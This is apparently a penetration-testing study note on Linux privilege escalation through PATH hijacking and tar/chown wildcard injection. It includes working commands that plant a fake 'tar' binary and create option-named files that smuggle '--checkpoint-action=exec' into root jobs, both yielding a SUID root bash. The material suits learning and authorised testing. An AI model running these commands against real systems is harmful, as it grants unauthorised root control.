---
tags: [privesc-linux]
---
# PATH Hijacking & Wildcard Injection

> Two closely-related tricks: make a privileged program run *your* binary by abusing how it resolves command
> names or expands wildcards.
> Related: [[Cron Jobs]] · [[SUID SGID and Capabilities]] · [[Sudo Exploitation]]

## PATH hijacking
When a program calls another command by **name only** (`system("service ...")`, `ps`, `cat`, `backup`) instead
of a full path (`/usr/bin/service`), the shell searches `$PATH` directories in order. If a directory you can
**write to** appears *before* the real one, your fake binary runs instead — with the privileged program's
privileges (root, if it's a SUID binary or a root cron/sudo command).

### When it applies
- A **SUID binary** that calls a command by relative name (find via `strings`/`ltrace`). → [[SUID SGID and Capabilities]]
- A **root cron script** using relative command names. → [[Cron Jobs]]
- A **sudo-allowed script** that does the same. → [[Sudo Exploitation]]

### Exploit
```bash
# Say /opt/backup (SUID root) runs `tar` by name. Create a fake tar:
cd /tmp
echo -e '#!/bin/bash\ncp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > tar
chmod +x tar
export PATH=/tmp:$PATH        # put your dir first
/opt/backup                    # runs YOUR tar as root
/tmp/rootbash -p               # → root
```
For sudo cases that preserve PATH, or where you control PATH going into the call, same idea.

## Wildcard (argument) injection
When a script runs a command with a **wildcard** (`tar -czf backup.tar.gz *`, `chown user *`, `rsync ... *`) in
a directory you can write to, the shell expands `*` into the **filenames** — and if you create files named like
**command-line options**, those options get passed to the program. You smuggle arguments via filenames.

### The classic: `tar` with `*`
`tar` supports `--checkpoint-action=exec=...`. If a root cron runs `tar -czf /backup.tgz *` in a writable dir:
```bash
cd /writable/dir
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' > shell.sh
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'
# when cron runs `tar ... *`, the shell expands to:
#   tar ... --checkpoint=1 --checkpoint-action=exec=sh\ shell.sh
# → tar executes shell.sh as root
/tmp/rootbash -p
```

### Other wildcard-abusable commands
- **`chown` / `chmod` with `*`** → drop a file named `--reference=/somefile` to copy its owner/perms.
- **`rsync` with `*`** → `-e`/`--rsh` filename tricks.
- **`7z`, `zip`** → `@listfile` / option-file tricks to read arbitrary files.
Look these up on GTFOBins under the specific binary.

## How to spot these
- `strings`/`ltrace` a SUID binary → relative command call = PATH hijack candidate.
- `pspy` shows a root job running `tar ... *` / `chown ... *` in a writable dir = wildcard candidate.
- Read cron/sudo scripts line by line for relative commands and wildcards. → [[Cron Jobs]]

## Pitfalls  #rabbit-hole
- The privileged process resets PATH internally (`env -i`, absolute PATH set at top) → PATH hijack won't work.
- Wildcard is in a dir you *can't* write to → no injection.
- Filename options need exact `--` handling: `touch -- '--checkpoint=1'` so the shell doesn't treat it as a flag.
- Forgetting `-p` on the resulting SUID bash. → [[SUID SGID and Capabilities]]
